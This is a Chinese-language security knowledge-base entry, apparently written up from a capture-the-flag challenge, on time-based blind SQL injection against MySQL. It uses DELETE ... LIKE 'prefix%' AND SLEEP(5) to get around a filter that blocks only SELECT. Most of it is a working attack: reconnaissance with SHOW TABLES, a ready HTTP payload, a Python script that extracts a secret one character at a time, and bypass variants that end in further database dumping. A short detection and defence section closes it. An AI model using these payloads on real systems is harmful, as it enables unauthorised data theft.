---
id: web-generic-sqli-delete-like-sleep-non-destructive-time-blind
title: SELECT 被黑名单禁用时用 DELETE ... WHERE col LIKE '前缀%' AND SLEEP(5) 做非破坏时间盲注：单语句入口下 show 侦查 + 逐字符猜解
type: scenario
domain: web
path: web/generic/sqli
technique: delete-like-sleep-time-blind
tags:
- sqli
- mysql
- time-blind
- delete
- like
- blacklist
- waf-bypass
- single-statement
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1176
  verified_at: '2026-12-13T17:36:09+08:00'
  notes: 已对照原文全文核对：show tables与show columns侦查、delete from flag where data like 前缀加and sleep(5)的时间盲注构造、SLEEP返回0使WHERE恒假不删数据、脚本逐字符猜解均与原文一致；原文该题两张结果图未随正文提供，按文字与脚本核对，未在本机复跑
url: /docs/web/generic/sqli/web-generic-sqli-delete-like-sleep-non-destructive-time-blind/
draft: false
kb_aliases:
- DELETE 时间盲注
- 无 SELECT 盲注
- 单语句 SQL 注入
- show tables 侦查
- LIKE 前缀猜解
- DELETE ... SLEEP 盲注
---

## 一句话结论

当注入点只能执行一条完整 SQL 语句、且黑名单只禁用 `select` 等关键字时，可用 `DELETE FROM <表> WHERE <列> LIKE '<已猜前缀><候选字符>%' AND SLEEP(5)` 作为时间盲注 oracle：`LIKE` 命中时 `AND` 右侧的 `SLEEP(5)` 才被求值、响应延迟 5 秒，未命中则立即返回；由于 `SLEEP()` 返回 0 使整个 `WHERE` 恒假，命中行也不会被真正删除，可在不破坏数据的前提下逐字符取出列值。

## 原理

- **黑名单禁 `select` 不等于禁查询能力**：MySQL 的 `DELETE`、`UPDATE`、`INSERT`、`SHOW` 等语句都能携带 `WHERE` 条件并引用表数据；只过滤 `select` 关键字的黑名单留出了完整的盲注求值面。
- **先侦查再盲注**：`SHOW TABLES` 列出库中的表，`SHOW COLUMNS FROM <表>` 列出字段名，二者通常不在黑名单里；确认存有秘密的表名与列名（如 `flag` 表的 `data` 列），再用 `LIKE` 对该列做前缀匹配。
- **时间 oracle 的构造**：`WHERE data LIKE 'flag{x%' AND SLEEP(5)`。若存在以该前缀开头的行，`LIKE` 为真，MySQL 继续对 `AND` 右侧求值，`SLEEP(5)` 执行并让响应延迟约 5 秒；若没有任何行匹配，右侧不被求值（AND 短路），响应正常。延迟与否即编码了"该前缀是否存在"。
- **为什么是非破坏性的**：`SLEEP(5)` 的返回值为 0，`LIKE(1) AND 0 = 0`，`WHERE` 对所有行均为假，DELETE 不删除任何行。这一性质只对"返回假值"的延时函数（`SLEEP`、部分 `BENCHMARK` 用法）成立；若把右侧换成恒真表达式（如 `AND 1=1`）或返回非零的函数，DELETE 会真实删除命中行，测试时应避免。
- **逐字符猜解**：已知前缀 P，枚举候选字符 c，发送 `LIKE 'Pc%' AND SLEEP(5)`；超时说明存在以 `Pc` 开头的行，将 c 并入前缀继续，直到遇到结尾（如 `}`）或脚本判定完成。`%` 是通配符，若秘密中可能含 `%`/`_` 需转义；字符集要覆盖目标格式的全部字符。
- **边界**：要求数据库用户对目标表有 DELETE 权限（多数注入场景满足）；`sleep` 未被禁用/过滤；`LIKE` 在目标列上按预期工作；表较大时 `LIKE '%...'` 可走全表扫描，延迟稳定但耗时增加；若 `SLEEP` 被 WAF 拦，可改用 `BENCHMARK(大次数, MD5(...))` 等重查询构造延迟。

## 触发条件

- 存在把用户输入当作整条 SQL 语句执行的注入点（单语句限制），且数据库为 MySQL/MariaDB。
- 黑名单/过滤器只拦截 `select`（或类似关键词），`delete`、`show`、`like`、`sleep` 未被拦截。
- 已知或可通过 `show tables`/`show columns` 得到目标表名与列名；数据库用户具备对应 DELETE 与 SELECT 权限。
- 响应时间可观测（无回显也能用延迟判断）。

## 利用步骤

1. `SHOW TABLES` 确认表清单，定位疑似存 secret 的表；`SHOW COLUMNS FROM <表>` 取列名与类型。
2. 验证 oracle：构造 `DELETE FROM <表> WHERE <列> LIKE '<已知前缀>%' AND SLEEP(5)`，对比命中与不命中两种前缀的响应时间（如 5 秒 vs 毫秒级）。
3. 初始化前缀（如 `flag{`），遍历字符集 `[a-z0-9-{}_]`，逐个提交前缀 + 候选字符 + `%` 的 payload，以响应超时判定命中。
4. 命中字符追加到前缀，重复直到读到结尾符；必要时收窄/扩大字符集并处理 `%`、`_` 的转义。
5. 记录结果后复查数据未被删除（同一条 `SHOW COLUMNS`/`DELETE ... WHERE 1=0` 类无副作用查询或授权环境下的数据核对），确认非破坏性。

## PoC

单次探测（`flag{4` 为已猜前缀、下一次猜测字符 `c`）：

```http
GET /?sql=delete%20from%20flag%20where%20data%20like%20%27flag%7B4c%25%27%20and%20sleep(5) HTTP/1.1
Host: target
```

最小脚本（超时 5 秒内未返回即视为命中）：

```python
import requests, string

charset = string.ascii_lowercase + string.digits + "-_{}"
prefix = "flag{"
url = "http://target/?sql=delete%20from%20flag%20where%20data%20like%20%27"
suffix = "%25%27%20and%20sleep(5)"
for _ in range(64):
    for c in charset:
        try:
            requests.get(url + prefix + c + suffix, timeout=4)
        except Exception:
            prefix += c
            print(prefix)
            break
```

说明：按原文文字与脚本整理，原文该题的可视化结果图片未随正文提供，未在本机复跑；`SLEEP()` 返回 0 是非破坏性的前提，使用其它延时表达式前必须核实其返回值。

## 变体与关联

- **UPDATE 形态**：`UPDATE <表> SET <列>=<列> WHERE <列> LIKE 'Pc%' AND SLEEP(5)`，`SET 列=列` 不改变数据，同样只依赖延时 oracle；已有注入点本身就是 UPDATE 语句的案例见 [[web-generic-sqli-cmsv6-edu-security-officer-disable-ids]]。
- **DELETE 语句已有注入点**：当业务 SQL 本身就是 DELETE 时，闭合引号后同样可用 `AND SLEEP()` 做盲注，见 [[web-generic-sqli-dedecms-v6-sys-admin-user-delete]]。
- **时间盲注通用构造与函数过滤绕过**：`if(...)`、`CASE WHEN ... THEN SLEEP()`、子查询包裹 `SLEEP` 等写法见 [[web-generic-sqli-blind-filter-bypass-functions]]。
- **边界**：若 `show` 也被禁，可尝试 `information_schema` 或报错；若 DELETE 权限被回收，可换 `UPDATE` 或堆叠语句；若 `SLEEP` 被拦，可换 `BENCHMARK`/重查询；拿到列值后按需继续拖库。

## 检测与防御

- 数据库层：使用参数化查询/预编译，禁止把请求参数当整条 SQL；给应用账号最小权限，移除不必要的 DELETE/UPDATE 权限。
- 过滤层：黑名单不能只禁 `select`，应结合语法解析与白名单；对 `sleep(`、`benchmark(`、`delete ... where ... like` 等组合告警，而不仅是关键字。
- 监控：慢查询日志中 `SLEEP`/`BENCHMARK` 调用、同一会话短时间大量结构相似的 DELETE/UPDATE 且长时间运行、响应时间异常波动；对 `SHOW TABLES`/`SHOW COLUMNS` 的异常访问也纳入审计。
